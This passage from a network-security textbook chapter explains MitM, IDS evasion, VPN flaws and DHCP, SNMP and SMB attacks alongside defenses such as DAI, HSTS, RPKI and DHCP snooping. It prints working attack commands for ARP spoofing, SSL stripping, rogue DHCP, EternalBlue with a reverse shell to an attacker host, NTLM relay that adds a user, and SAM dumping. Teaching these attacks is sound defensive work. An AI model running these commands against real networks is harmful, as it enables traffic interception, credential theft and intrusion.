Traffic is routed through the CDN's "scrubbing centers" where attack traffic is identified and dropped before clean traffic is forwarded to the origin. Cloudflare's Magic Transit routes traffic via BGP to their 200+ PoPs (Points of Presence) for filtering.

**BGP Blackholing:**
The victim's ISP announces a BGP route for the victim's IP address pointing to a null route (a black hole). All traffic — both attack and legitimate — to that IP is dropped. This stops the DDoS but also takes the victim offline. It is a last resort when the attack volume is destroying the ISP's infrastructure.

**RTBH (Remotely Triggered Black Hole):**
A more targeted version of BGP blackholing where the victim signals their ISP (via BGP community tags) to blackhole traffic before it enters their network. Can be triggered remotely without manual ISP intervention.

**Rate Limiting and Connection Limits:**
Web servers and load balancers can limit connections per source IP. nginx's `limit_req` and `limit_conn` modules are examples. Challenge: attackers use botnets with many IPs.

**CAPTCHAs:**
For Layer 7 attacks, serving CAPTCHAs to suspected bots prevents automated floods from reaching the application. Modern CAPTCHAs (hCaptcha, Google reCAPTCHA v3) use behavioral analysis.

**Anycast Routing:**
The same IP address is announced from multiple geographically distributed data centers. DDoS traffic is distributed across all of them rather than hitting a single point. Each node absorbs a fraction of the attack, and the total capacity across all nodes exceeds the attack volume.

---

## 7.4 Man-in-the-Middle (MitM) Attacks

### What It Is

A Man-in-the-Middle attack is when an attacker secretly positions themselves in the communication path between two parties. Both parties think they are talking directly to each other, but all traffic passes through the attacker, who can read, modify, or block it.

**Simple analogy:** Imagine intercepting someone's mail, reading it, resealing the envelope, and passing it along. The sender and receiver think communication was direct, but you saw everything.

---

### 7.4.1 ARP Poisoning — The Most Common LAN MitM

#### How ARP Works

ARP (Address Resolution Protocol) resolves IP addresses to MAC (physical) addresses on a local network segment. When your computer wants to send a packet to 192.168.1.1 (the gateway), it broadcasts an ARP request: "Who has 192.168.1.1? Tell 192.168.1.50."

The gateway responds: "192.168.1.1 is at MAC address aa:bb:cc:dd:ee:ff."

Your computer caches this mapping in its ARP table. You can view it:

```bash
# View ARP table on Linux
arp -a
ip neigh show

# View ARP table on Windows
arp -a
```

**Critical weakness:** ARP has NO authentication. Anyone can send ARP replies claiming any IP address has any MAC address, and computers will believe it and update their cache — even if they never asked.

#### ARP Spoofing Attack

The attacker sends gratuitous (unsolicited) ARP replies to the victim and the gateway:
- To victim: "192.168.1.1 (gateway) is at MY MAC address"
- To gateway: "192.168.1.X (victim) is at MY MAC address"

Now the victim sends traffic meant for the gateway to the attacker instead. The gateway sends traffic meant for the victim to the attacker. The attacker forwards everything, remaining invisible. All traffic flows through the attacker.

#### ARP Spoofing Attack Flow

```
BEFORE ARP POISONING:

[Victim]              [Gateway]           [Internet]
192.168.1.50          192.168.1.1
MAC: aa:aa:aa         MAC: bb:bb:bb
     |                     |
     |----[Switch]---------|-----------> [Internet]
          LAN traffic goes directly between victim and gateway


AFTER ARP POISONING:

[Victim]     [Attacker]      [Gateway]     [Internet]
192.168.1.50 192.168.1.99    192.168.1.1
MAC: aa:aa   MAC: cc:cc:cc   MAC: bb:bb
     |            |               |
     |--[Switch]--|---[Switch]----|-----------> [Internet]

Victim's ARP table: 192.168.1.1 -> cc:cc:cc  (attacker's MAC!)
Gateway's ARP table: 192.168.1.50 -> cc:cc:cc (attacker's MAC!)

Traffic flow: Victim -> Attacker -> Gateway -> Internet
                      ^                ^
                      |                |
               Attacker sees      Attacker sees
               ALL outbound       ALL inbound
               traffic            traffic
```

#### ARP Poisoning Tools

```bash
# arpspoof (from dsniff package) — classic tool
# Enable IP forwarding first (so traffic gets forwarded)
echo 1 > /proc/sys/net/ipv4/ip_forward

# Poison victim's ARP cache (tell victim attacker = gateway)
arpspoof -i eth0 -t 192.168.1.50 192.168.1.1

# Poison gateway's ARP cache (tell gateway attacker = victim)
# Run in second terminal
arpspoof -i eth0 -t 192.168.1.1 192.168.1.50

# ettercap — ARP poisoning with sniffing
ettercap -T -q -i eth0 -M arp:remote /192.168.1.50// /192.168.1.1//

# bettercap — modern, comprehensive MitM framework
bettercap -iface eth0
# Then in bettercap console:
# net.probe on          (discover hosts)
# set arp.spoof.targets 192.168.1.50
# arp.spoof on          (start ARP poisoning)
# net.sniff on          (capture traffic)
```

#### What Attacker Can Do After ARP Poisoning

1. **Passive sniffing**: Capture all unencrypted traffic — credentials, session tokens, sensitive data
2. **SSL stripping**: Downgrade HTTPS to HTTP (see next section)
3. **Content injection**: Inject malicious JavaScript into HTTP responses
4. **Session hijacking**: Steal session cookies and impersonate the user
5. **DNS spoofing**: Intercept and modify DNS responses to redirect to malicious sites

#### Defenses Against ARP Poisoning

- **Dynamic ARP Inspection (DAI)**: A feature on managed switches that validates ARP packets. The switch maintains a DHCP snooping table mapping IP addresses to MAC addresses. ARP replies that do not match this table are dropped.
- **Static ARP entries**: Manually configure the gateway's MAC in critical systems. Cannot be overwritten by ARP spoofing. Not scalable for large networks.
- **HTTPS everywhere**: Even if traffic is intercepted, encrypted content cannot be read.
- **VLANs**: Segment the network so attacker and victim are on different broadcast domains.
- **XDR/NDR tools**: Detect ARP anomalies (multiple MACs claiming the same IP, gratuitous ARPs).

---

### 7.4.2 SSL Stripping

#### What It Is

SSL stripping (invented by Moxie Marlinspike, 2009) exploits the fact that users often type just `http://` or just the domain name in their browser, not `https://`. The very first HTTP request is unencrypted. An attacker positioned as MitM intercepts this first request and maintains an HTTPS connection to the server while serving HTTP to the victim.

**Simple analogy:** You ask for secure mail, but the postman intercepts your request and opens a secure channel to the recipient himself. He then delivers you the contents in regular (readable) mail, pretending everything went through normally.

#### SSL Stripping Attack Flow

```
WITHOUT SSL STRIPPING (normal HTTPS):

[Victim Browser]                              [Web Server]
       |                                            |
       |----HTTP GET / --------------------------->|
       |                                            |
       |<---HTTP 301 Redirect to HTTPS-------------|
       |                                            |
       |====HTTPS Request=========================>|
       |<===HTTPS Response (encrypted)=============|
       |                                            |
   [Browser shows padlock]


WITH SSL STRIPPING (MitM active):

[Victim Browser]  [Attacker]               [Web Server]
       |               |                        |
       |--HTTP GET /--->|                        |
       |               |===HTTPS GET /==========>|
       |               |<===HTTPS Response=======|
       |<--HTTP Response-|  (attacker decrypts    |
       |  (unencrypted) |   and serves to victim  |
       |               |   in HTTP)               |
       |                                          |
   [NO padlock!]  [Attacker sees everything]
```

#### SSL Stripping with bettercap

```bash
# Full SSL stripping attack
bettercap -iface eth0 -eval "set https.proxy.sslstrip true; https.proxy on; arp.spoof on"
```

#### HSTS — The Defense Against SSL Stripping

HTTP Strict Transport Security (HSTS) is a web security policy mechanism that forces browsers to only connect via HTTPS. When a server sends the HSTS header, the browser stores the policy and will refuse to make HTTP connections to that host for the specified duration — even if the user types `http://`.

```
HTTP Response Header:
Strict-Transport-Security: max-age=31536000; includeSubDomains; preload
```

- `max-age=31536000`: Remember this policy for 1 year (in seconds)
- `includeSubDomains`: Apply to all subdomains too
- `preload`: Include in browser's built-in HSTS preload list

**HSTS Preloading:** Browsers (Chrome, Firefox, Safari, Edge) ship with a hardcoded list of domains that must always use HTTPS. Even on a first visit, the browser will refuse HTTP. This defeats SSL stripping even on first connection. Organizations can submit their domains at https://hstspreload.org.

**Why HSTS defeats SSL stripping:** The attacker intercepts the HTTP request before the browser has a chance to connect via HTTPS. But with HSTS, the browser never makes that first HTTP request — it upgrades to HTTPS internally before sending any packet. There is no HTTP request for the attacker to intercept.

---

### 7.4.3 BGP Hijacking

#### What Is BGP

BGP (Border Gateway Protocol) is the routing protocol that connects autonomous systems (ASes) on the internet. Each AS is a large network (ISP, cloud provider, large organization) with its own BGP router. BGP is how routers learn which AS is responsible for which IP address blocks. There is no central authority — BGP is based on trust between peer networks.

#### BGP Hijacking Attack

An attacker (or compromised router) announces BGP routes for IP prefixes they do not own. If the malicious announcement reaches other BGP routers and is believed, traffic destined for the victim's IP addresses is rerouted to the attacker.

BGP prefers more specific prefixes. If the victim owns 192.0.2.0/24, an attacker announcing 192.0.2.0/25 (a more specific /25) will attract traffic — even though the /25 is a subset of the victim's /24.

#### Real-World BGP Hijacking Examples

**Pakistan Telecom to YouTube (February 2008):**
Pakistan Telecom, trying to block YouTube for Pakistani users, accidentally announced YouTube's IP prefix (208.65.153.0/24) to the global internet with a more specific route. Within minutes, YouTube traffic from around the world was routing to Pakistan Telecom, which had no way to serve it. YouTube was inaccessible globally for about 2 hours.

**Rostelecom to Financial Sites (April 2020):**
Russia's Rostelecom accidentally hijacked BGP routes for major financial institutions including Visa, Mastercard, HSBC, and others. Routes normally announced by these organizations appeared from Rostelecom for about an hour. Investigators assessed it was likely accidental but demonstrated how disruptive such hijacks can be.

**Amazon Route 53 / MyEtherWallet (April 2018):**
Attackers hijacked AWS's Route 53 DNS IP addresses via BGP. DNS queries for MyEtherWallet (cryptocurrency wallet) were redirected to a phishing site, stealing approximately $160,000 in Ethereum from users who did not notice the HTTPS certificate warning.

#### Impact

BGP hijacking can:
- Blackhole traffic (make a service unreachable)
- Intercept traffic at scale (internet-wide MitM)
- Perform DNS hijacking by targeting DNS infrastructure IPs

#### RPKI — The Defense Against BGP Hijacking

Resource Public Key Infrastructure (RPKI) allows IP address block holders to cryptographically sign records stating which ASes are authorized to originate routes for their prefixes. These signed records are called Route Origin Authorizations (ROAs).

BGP routers that perform Route Origin Validation (ROV) check incoming BGP announcements against the RPKI database. If a route is "RPKI invalid" (announced by an AS not listed in the ROA for that prefix), it is rejected.

**Challenges with RPKI deployment:**
- Requires all networks to deploy it — partial deployment only protects against hijacks from non-RPKI paths
- ROA misconfiguration can accidentally black-hole your own traffic
- Large ISPs have been slow to enforce RPKI invalid routes
- Does not protect against path manipulation — only route origin

As of 2024, major providers (AT&T, Cogent, Telia, NTT) have deployed RPKI, but global adoption remains incomplete.

---

### 7.4.4 DHCP Spoofing

DHCP spoofing involves running a rogue DHCP server on the network. When clients broadcast DHCPDISCOVER messages seeking an IP address, both the legitimate DHCP server and the rogue server respond. Whichever responds first wins. The rogue server hands out IP configuration with the attacker's machine as the default gateway, instantly positioning the attacker as MitM for all traffic from that client.

```bash
# Rogue DHCP server with dnsmasq (DO NOT run on production networks)
dnsmasq --no-daemon \
        --interface=eth0 \
        --dhcp-range=192.168.1.100,192.168.1.200,12h \
        --dhcp-option=3,192.168.1.99 \
        --dhcp-option=6,192.168.1.99
# Option 3 = default gateway = attacker
# Option 6 = DNS server = attacker
```

**Defense:** DHCP snooping on managed switches limits which ports can act as DHCP servers.

---

### 7.4.5 Evil Twin Wi-Fi

An evil twin attack creates a rogue Wi-Fi access point with the same SSID (network name) as a legitimate network. If the rogue AP broadcasts a stronger signal, clients may automatically connect to it.

```bash
# Create evil twin with hostapd-wpe (WPA Enterprise capture)
hostapd-wpe evil_twin.conf

# Using airbase-ng (from aircrack-ng suite)
airbase-ng -e "TargetNetwork" -c 6 wlan0mon
```

Once connected, victims' traffic passes through the attacker's machine. Captive portals can harvest credentials. WPA handshakes can be captured for offline cracking.

---

## 7.5 Firewalls and IDS/IPS

### What They Are

Firewalls are network security devices that monitor and control network traffic based on rules. Think of them as security guards at building entrances — they check credentials (packet headers) and decide who gets in or out. IDS/IPS are the security cameras and automated response systems that watch for suspicious behavior inside.

---

### 7.5.1 Stateless Firewalls

A stateless firewall inspects each packet individually. It matches the packet's headers (source IP, destination IP, source port, destination port, protocol) against a rule list and applies the matching rule.

```bash
# iptables stateless rule examples
# Allow SSH inbound
iptables -A INPUT -p tcp --dport 22 -j ACCEPT

# Allow HTTP inbound
iptables -A INPUT -p tcp --dport 80 -j ACCEPT

# Allow outbound traffic
iptables -A OUTPUT -p tcp -j ACCEPT

# Drop everything else
iptables -A INPUT -j DROP
```

**Limitations:**
- No concept of "connection" — treats each packet independently
- Cannot distinguish SYN (new connection) from ACK (existing connection)
- Vulnerable to fragment attacks (attack payload split across fragments)
- Cannot allow "responses" to outbound traffic — must create separate inbound rules
- Easily bypassed by using allowed ports (port 80/443) for non-HTTP traffic

---

### 7.5.2 Stateful Firewalls

Stateful firewalls track the state of TCP connections. They maintain a connection state table and understand the full context of each packet within an ongoing conversation.

```
Connection State Table Example:
+---------------+-----------+----------+----------+----------+
| Source IP     | Src Port  | Dst IP   | Dst Port | State    |
+---------------+-----------+----------+----------+----------+
| 192.168.1.50  | 54321     | 8.8.8.8  | 443      | ESTAB    |
| 10.0.0.5      | 49152     | 1.2.3.4  | 80       | SYN_SENT |
| 192.168.1.100 | 60000     | 5.6.7.8  | 22       | ESTAB    |
+---------------+-----------+----------+----------+----------+
```

TCP states tracked: SYN_SENT, SYN_RECEIVED, ESTABLISHED, FIN_WAIT, CLOSE_WAIT, CLOSED.

```bash
# iptables stateful rule examples
# Allow established connections back in
iptables -A INPUT -m state --state ESTABLISHED,RELATED -j ACCEPT

# Allow new connections out (and track them)
iptables -A OUTPUT -m state --state NEW,ESTABLISHED -j ACCEPT

# Allow new inbound SSH connections
iptables -A INPUT -p tcp --dport 22 -m state --state NEW -j ACCEPT
```

Stateful firewalls are significantly more secure than stateless because they understand which inbound traffic is a legitimate response to an outbound connection versus new, unsolicited traffic.

---

### 7.5.3 NGFW — Next-Generation Firewalls

Next-Generation Firewalls (NGFWs) add application-layer (Layer 7) awareness to traditional stateful inspection. They can identify not just that traffic is on port 443, but what application is using it. Notable NGFW capabilities:

**Deep Packet Inspection (DPI):**
Instead of inspecting only headers, NGFWs inspect payload content. This allows detecting application protocols regardless of what port they run on.

**TLS/SSL Inspection:**
NGFWs can act as a transparent proxy for HTTPS traffic. They terminate the TLS connection from the client (presenting their own certificate), inspect the decrypted content, then re-encrypt and forward to the server. This is a man-in-the-middle by design, allowing inspection of encrypted traffic. Requires deploying the NGFW's CA certificate to all client machines.

**Application Identification (Layer 7):**
Identify specific applications by their traffic patterns:
- Netflix vs YouTube vs Twitch (all HTTPS, but distinguishable by behavior and server IPs)
- Skype vs Teams vs Zoom
- Malware C2 traffic even if it mimics legitimate applications

**User Identity Integration:**
Integrate with Active Directory to tie network traffic to individual users, not just IP addresses. Policies can be based on "Sales team" or "specific user John Doe" rather than IP ranges.

**Examples:** Palo Alto Networks (PAN-OS), Fortinet FortiGate, Check Point NGFW, Cisco Firepower, Juniper SRX.

---

### 7.5.4 IDS vs IPS

```
IDS/IPS PLACEMENT IN NETWORK:

Internet
    |
[Border Router]
    |
[Firewall]
    |
    +------ [IDS Sensor] (out-of-band / tap)
    |       Receives copy of traffic
    |       Alerts only, does NOT block
    |
[Core Switch]  <-- IPS deployed inline here
    |          Traffic MUST pass through IPS
    |          IPS can block in real-time
[Internal Network]
```

**IDS (Intrusion Detection System):**
Monitors traffic and generates alerts when suspicious activity is detected. It is deployed out-of-band (via a SPAN port or network tap) — traffic is NOT forced through it, so it cannot block anything. The advantage: if the IDS has a bug or fails, traffic continues flowing normally.

**IPS (Intrusion Prevention System):**
Deployed inline — traffic MUST pass through the IPS. It can actively drop, reset, or block traffic matching attack signatures. The disadvantage: if the IPS fails or has high false positive rates, it can block legitimate traffic.

**Detection Methods:**

Signature-based detection:
- Compares traffic against a database of known attack patterns (signatures)
- Low false positive rate for known attacks
- Fast matching
- Cannot detect zero-day attacks (no signature yet)
- Requires constant signature updates

Anomaly-based detection:
- Establishes a baseline of "normal" traffic behavior
- Alerts on deviations from baseline
- Can detect novel attacks
- Higher false positive rate (normal behavior sometimes looks anomalous)
- Takes time to build baseline; sensitive to baseline poisoning

**Snort — Open Source IDS/IPS:**

Snort is the most widely deployed open-source IDS/IPS, now maintained by Cisco. It can operate in IDS mode (alerting) or IPS mode (blocking via iptables integration).

```
Snort rule syntax:
action  proto  src_ip  src_port  direction  dst_ip  dst_port  (options)

alert tcp any any -> $HOME_NET 23 (msg:"Telnet connection attempt"; sid:1000001; rev:1;)

More complex rule examples:
alert tcp any any -> $HOME_NET 22 (msg:"SSH brute force attempt"; \
    flow:to_server,established; \
    detection_filter:track by_src, count 5, seconds 60; \
    sid:1000002;)

alert http any any -> any any (msg:"SQL injection attempt"; \
    http.uri; content:"OR 1=1"; nocase; \
    sid:1000003;)
```

**Suricata:**
A multi-threaded, open-source IDS/IPS with better performance than Snort on modern multi-core hardware. Compatible with Snort rules but also supports its own rule language.

**Zeek (Bro):**
Not an IDS/IPS — Zeek is a network analysis framework that generates structured logs. Used for network forensics, threat hunting, and as a data source for SIEM systems.

---

### 7.5.5 IDS/IPS Evasion Techniques

Attackers spend significant effort evading IDS/IPS systems. Understanding these techniques is essential for defenders to evaluate their detection capabilities.

**Fragmentation:**
Split attack payload across multiple IP fragments. Each fragment individually looks benign. Only when reassembled at the target do they form the attack. Some IDS systems do not reassemble fragments before checking.

```bash
# Nmap fragmented packet scan
sudo nmap -f target.com         # 8-byte fragments
sudo nmap -ff target.com        # 16-byte fragments
sudo nmap --mtu 24 target.com   # custom fragment size

# fragroute tool — fragments and reorders packets
fragroute -f fragroute.conf target.com
```

**URL and Character Encoding:**
Web attacks can be encoded in various ways to avoid signature matching:
- URL encoding: `/etc/passwd` becomes `%2Fetc%2Fpasswd`
- Double URL encoding: `%252Fetc%252Fpasswd`
- Unicode: overlong UTF-8 representations of the same character
- HTML entities in SQL injection
- Null bytes mixed in: `se%00lect`

**Encryption and Tunneling:**
Using HTTPS, SSH tunnels, or DNS tunneling hides payload content from IDS that cannot inspect encrypted traffic. Unless the IDS performs TLS inspection, encrypted attack traffic passes through undetected.

**Timing-Based Evasion:**
Slow enough attacks fly under rate-based detection thresholds:

```bash
# Extremely slow Nmap scan (one probe every 5 minutes)
nmap -T0 target.com

# Custom timing
nmap --scan-delay 60s target.com
```

**TTL Manipulation — Insertion and Evasion:**

These are the most sophisticated evasion techniques:

Insertion attack: Attacker sends a packet with a TTL high enough to reach the IDS but too low to reach the target host. The IDS sees this packet and incorporates it into its traffic analysis. The target host never receives it (packet dies before arriving). This "inserts" phantom data into the IDS's view of the traffic stream.

Evasion attack: Attacker sends a packet with a TTL that reaches the target but not the IDS (placed before the target). The IDS does not see this packet, but the target does. This allows data to reach the target without the IDS seeing it.

```
TTL EVASION:

[Attacker] ----------[IDS]--------[Target Host]
              TTL=5          TTL=1 (packet reaches target,
                                    IDS never saw it)

Attacker calibrates TTL to just reach target,
bypassing the IDS placed at an earlier hop.
```

---

## 7.6 VPN Security

### What VPNs Do

A VPN (Virtual Private Network) creates an encrypted tunnel between two endpoints, protecting traffic from eavesdropping and providing the appearance of a direct network connection. Like a secure underground tunnel connecting two buildings — people traveling through it are invisible to observers on the street.

---

### 7.6.1 VPN Protocols Compared

#### PPTP (Point-to-Point Tunneling Protocol)

**Status: BROKEN. Do not use.**

PPTP was Microsoft's first attempt at a VPN protocol. Its authentication mechanism, MS-CHAPv2, was cryptographically broken in 2012 by Moxie Marlinspike and David Hulton. Given the captured handshake (obtainable via passive sniffing), an attacker can recover the plaintext password in real time using cloud computing resources. There is no remediation — the protocol is fundamentally insecure.

#### L2TP/IPSec (Layer 2 Tunneling Protocol over IPSec)

L2TP itself provides no encryption — it encapsulates data. IPSec provides the encryption layer. Together they work but are slower (double encapsulation) and more complex to configure. Documents published in the Snowden leaks (2013) suggested the NSA had weakened or could decrypt IPSec in some configurations. The IETF has not officially confirmed specific weaknesses.

#### OpenVPN

OpenVPN is a mature, widely trusted, open-source VPN using TLS (via OpenSSL) for both authentication and data channel encryption. It is highly configurable:
- Supports both TCP and UDP (UDP preferred for performance)
- Can run on any port (commonly 1194/UDP, but often 443/TCP to evade firewalls)
- Supports certificates, pre-shared keys, or username/password authentication
- Widely audited and trusted

#### WireGuard

WireGuard is the modern VPN protocol (merged into Linux kernel 5.6 in 2020). Key advantages:
- Minimal codebase: approximately 4,000 lines of code vs OpenVPN's approximately 70,000 (smaller attack surface)
- State-of-the-art cryptography: ChaCha20 (encryption), Poly1305 (MAC), Curve25519 (key exchange), BLAKE2s (hashing), SipHash24 (hashtable keys)
- No cryptographic agility — only one cipher suite (eliminates misconfiguration)
- Extremely fast: hardware-accelerated, often 2-5x faster than OpenVPN
- Stealth: responds only to packets with valid authentication (acts like a closed port otherwise)

```bash
# WireGuard configuration example (server)
[Interface]
PrivateKey = SERVER_PRIVATE_KEY
Address = 10.0.0.1/24
ListenPort = 51820

[Peer]
PublicKey = CLIENT_PUBLIC_KEY
AllowedIPs = 10.0.0.2/32

# WireGuard configuration (client)
[Interface]
PrivateKey = CLIENT_PRIVATE_KEY
Address = 10.0.0.2/24
DNS = 10.0.0.1

[Peer]
PublicKey = SERVER_PUBLIC_KEY
Endpoint = server.example.com:51820
AllowedIPs = 0.0.0.0/0  # route all traffic through VPN
PersistentKeepalive = 25
```

#### IPSec

IPSec is a suite of protocols for securing IP communications. It is the dominant VPN technology in enterprise networks. IPSec operates in two modes:

- **Transport mode**: Encrypts only the payload; IP header remains. Used for host-to-host.
- **Tunnel mode**: Encrypts the entire original IP packet; new IP header added. Used for site-to-site VPNs.

IKE (Internet Key Exchange) establishes the security associations:
- **IKEv1**: Older, more complex, has known weaknesses in aggressive mode
- **IKEv2**: Preferred, simpler, more secure, supports MOBIKE (mobility)

---

### 7.6.2 VPN Vulnerabilities

**Split Tunneling Misconfiguration:**
Split tunneling allows some traffic to bypass the VPN (going directly to the internet) while other traffic goes through it. When misconfigured, an attacker on the same local network can reach the victim's machine while corporate security controls only see VPN traffic.

**DNS Leaks:**
If the VPN client does not properly override the DNS server configuration, DNS queries may bypass the VPN tunnel and go to the ISP's DNS server. These queries reveal the sites you visit even though the actual traffic is encrypted. Test at dnsleaktest.com.

```bash
# Check for DNS leaks
dig whoami.akamai.net +short    # should return VPN's exit IP, not local IP
curl https://ifconfig.me        # should return VPN's IP
```

**IPv6 Leaks:**
Many VPN clients only create tunnels for IPv4 traffic. If the host has IPv6 connectivity, IPv6 traffic bypasses the VPN entirely. The solution is to disable IPv6 on the VPN interface or explicitly tunnel IPv6.

**WebRTC Leaks:**
Web browsers use WebRTC for peer-to-peer communications (video calls, etc.). WebRTC uses STUN servers to discover the client's real IP address for NAT traversal. Even through a VPN, WebRTC may leak the real IP address. Disable WebRTC in browser settings or use browser extensions.

**Critical VPN CVEs:**

CVE-2019-11510 (Pulse Secure SSL VPN):
An unauthenticated remote attacker could read arbitrary files from the VPN server, including `/etc/passwd` and cached VPN credentials. This was weaponized by ransomware groups (REvil, Maze) to gain initial access to enterprise networks. Patched in April 2019, but many organizations were still unpatched months later.

CVE-2019-19781 (Citrix ADC / NetScaler Gateway):
Directory traversal vulnerability allowing unauthenticated remote code execution. Citrix issued a mitigation (not a patch) before the full patch was available, and exploits were publicly released before many organizations had applied it. Widely exploited by APT groups.

**IKEv1 Aggressive Mode:**
When IKEv1 is configured in aggressive mode with pre-shared keys, the responder sends its hash of the PSK in the clear during negotiation. An attacker can capture this hash and perform offline dictionary/brute-force attacks to recover the pre-shared key.

```bash
# ike-scan — IKEv1 fingerprinting and aggressive mode testing
ike-scan -M target.com                           # main mode scan
ike-scan -M --aggressive --id test target.com    # aggressive mode test
```

---

## 7.7 Protocol-Specific Attacks

### 7.7.1 DHCP Attacks

DHCP (Dynamic Host Configuration Protocol) assigns IP addresses, subnet masks, default gateways, and DNS server addresses to hosts on a network. Two major attacks target DHCP:

#### DHCP Starvation

The attacker sends massive numbers of DHCPDISCOVER requests with spoofed (random) source MAC addresses. The DHCP server allocates an IP for each request, exhausting its pool of available addresses. Legitimate hosts that join the network or whose leases expire cannot obtain IP addresses.

```bash
# dhcpstarv tool (Kali Linux / BlackArch)
dhcpstarv -i eth0

# yersinia — multi-protocol attack tool with DHCP attack module
yersinia dhcp -attack 1 -interface eth0   # DHCP starvation
yersinia -G   # graphical interface
```

#### DHCP Spoofing / Rogue DHCP Server

After draining the legitimate DHCP pool (or racing against the legitimate server), the attacker runs a rogue DHCP server that hands out IP configuration with the attacker's machine set as the default gateway. All traffic from newly configured hosts flows through the attacker — instant MitM.

**Defense: DHCP Snooping**

DHCP snooping is a switch-level security feature that:
1. Classifies switch ports as "trusted" (uplinks, DHCP server ports) or "untrusted" (access ports)
2. Only allows DHCP server responses (DHCPOFFER, DHCPACK) from trusted ports
3. Drops DHCP server traffic from untrusted ports (where workstations connect)
4. Maintains a binding table of legitimate MAC-IP assignments (used by DAI)

---

### 7.7.2 SNMP Attacks

SNMP (Simple Network Management Protocol) allows monitoring and management of network devices (routers, switches, printers, servers). It uses a community string as a shared secret for authentication.

#### SNMPv1 and v2c — Community Strings in Cleartext

SNMPv1 and SNMPv2c transmit community strings in plaintext. Anyone on the network can capture them with a packet analyzer. The default community strings "public" (read-only) and "private" (read-write) are still present on countless devices worldwide.

With read-only access ("public"), attackers can enumerate:
- System information (OS, hostname, uptime)
- Network interfaces and routing tables
- ARP tables and MAC address tables
- Running processes and installed software
- Network statistics and performance data

With read-write access ("private"), attackers can modify device configuration.

```bash
# SNMP walk — enumerate all OIDs
snmpwalk -v2c -c public target_ip .1.3.6.1.2.1

# Get system description
snmpget -v2c -c public target_ip .1.3.6.1.2.1.1.1.0

# Get hostname
snmpget -v2c -c public target_ip .1.3.6.1.2.1.1.5.0

# Get routing table
snmpwalk -v2c -c public target_ip .1.3.6.1.2.1.4.21

# Get ARP table
snmpwalk -v2c -c public target_ip .1.3.6.1.2.1.4.22

# Change system hostname with write access
snmpset -v2c -c private target_ip .1.3.6.1.2.1.1.5.0 s "compromised_host"

# Fast community string brute force with onesixtyone
onesixtyone -c /usr/share/doc/onesixtyone/dict.txt -i targets.txt

# More comprehensive SNMP enumeration with snmpenum
snmpenum target_ip public windows.txt
```

#### SNMPv3 — The Secure Version

SNMPv3 adds proper authentication (HMAC-MD5 or HMAC-SHA) and encryption (DES or AES). Organizations should migrate all SNMP infrastructure to v3 with AES encryption and SHA authentication. If SNMPv1/v2c must remain (for legacy devices), restrict access to SNMP via ACLs and change community strings from defaults.

---

### 7.7.3 SMB (Server Message Block) Attacks

SMB is the Windows file sharing and network communication protocol. It runs on ports 445/TCP (modern) and 139/TCP (older, via NetBIOS). SMB has been the source of some of the most devastating cyberattacks in history.

#### EternalBlue — MS17-010 / CVE-2017-0144

**What it is:** A critical vulnerability in SMBv1 discovered by the NSA and code-named EternalBlue. The Shadow Brokers hacking group leaked it publicly on April 14, 2017. It allows unauthenticated remote code execution on any unpatched Windows system with SMBv1 enabled.

**How it works:** A buffer overflow vulnerability in the way SMBv1 handles certain transaction requests. An attacker can send a specially crafted SMB packet that overwrites memory and executes arbitrary code with SYSTEM privileges — the highest privilege level on Windows.

**Impact:** Used by WannaCry ransomware (May 2017) to spread to 230,000+ systems in 150 countries. Used by NotPetya (June 2017) to cause $10+ billion in damages globally. Still used by attackers today against unpatched systems.

```bash
# Metasploit EternalBlue module
use exploit/windows/smb/ms17_010_eternalblue
set RHOSTS target_ip
set PAYLOAD windows/x64/meterpreter/reverse_tcp
set LHOST attacker_ip
run

# Check if vulnerable without exploiting
nmap --script smb-vuln-ms17-010 target_ip
```

Patched by Microsoft as MS17-010 in March 2017 — two months before WannaCry. Systems that were unpatched had two months to apply the patch.

#### SMB Relay / NTLM Relay Attack

**What it is:** Instead of cracking captured NTLM hashes, relay them directly to another service to authenticate as the victim user.

**How NTLM authentication works:**

```
NTLM Authentication Flow:
Client                    Server
  |                         |
  |-- Authentication req -->|
  |                         |
  |<----- Challenge --------|   Server sends random 8-byte nonce
  |                         |
  |-- Response (HMAC of ----|
  |   hash+challenge) ------>|  Client sends hashed response
  |                         |
  |<----- Success/Fail -----|
```

**NTLM Relay Attack Flow:**

```
NTLM RELAY ATTACK:

[Victim PC]                [Attacker]              [Target Server]
     |                         |                         |
     | LLMNR/NBT-NS query      |                         |
     | "Who is \\fileserver?"  |                         |
     |------------------------>|                         |
     |                         |                         |
     | Attacker responds:      |                         |
     | "I am \\fileserver"     |                         |
     |<------------------------|                         |
     |                         |                         |
     | Victim starts NTLM auth |                         |
     |-- Auth Request -------->|                         |
     |                         |-- Relayed Auth Req ---->|
     |                         |<-- Challenge -----------|
     |<--- Challenge ----------|                         |
     |--- Response (Hash) ---->|                         |
     |                         |--- Relayed Response --->|
     |                         |<-- Access Granted ------|
     |                         |                         |
     |               [Attacker now authenticated         |
     |                to Target Server as Victim!]       |
```

The key insight: the attacker never needs to know the password. They intercept the authentication and relay it in real time.

**Tools for NTLM relay:**

```bash
# Step 1: Run Responder to capture/poison LLMNR/NBT-NS/MDNS requests
# (disable HTTP and SMB servers so impacket can use them for relay)
responder -I eth0 -rdwv

# Step 2: Run ntlmrelayx to relay captured auth to target
ntlmrelayx.py -t smb://target_server_ip -smb2support

# Execute command on relay
ntlmrelayx.py -t smb://target_ip -smb2support -c "net user hacker P@ss123 /add"

# Relay to multiple targets
ntlmrelayx.py -tf targets.txt -smb2support

# Relay to LDAP (Active Directory attacks)
ntlmrelayx.py -t ldap://domain_controller_ip --escalate-user attacker_user
```

**Responder** (by Laurent Gaffie) listens for LLMNR (Link-Local Multicast Name Resolution) and NBT-NS (NetBIOS Name Service) broadcast queries. When a Windows machine cannot resolve a hostname via DNS, it falls back to broadcasting on the local network. Responder responds to these broadcasts, claiming to be the requested host, and captures NTLM authentication attempts.

#### SMBGhost — CVE-2020-0796

A heap overflow vulnerability in SMBv3.1.1's compression handling, affecting Windows 10 1903/1909. Allows unauthenticated remote code execution or local privilege escalation. Wormable in theory (like EternalBlue) but less massively exploited due to faster patching response.

#### SMB Enumeration Tools

```bash
# List shares with null session (anonymous)
smbclient -L //target_ip -N

# List shares with credentials
smbclient -L //target_ip -U username%password

# Connect to a share
smbclient //target_ip/ShareName -U username%password

# smbmap — enumerate shares and permissions
smbmap -H target_ip
smbmap -H target_ip -u username -p password
smbmap -H target_ip -u username -p password --download 'ShareName\file.txt'

# CrackMapExec — comprehensive SMB Swiss army knife
crackmapexec smb target_ip -u username -p password
crackmapexec smb target_ip -u username -p password --shares
crackmapexec smb target_ip -u username -p password --sam   # dump SAM database
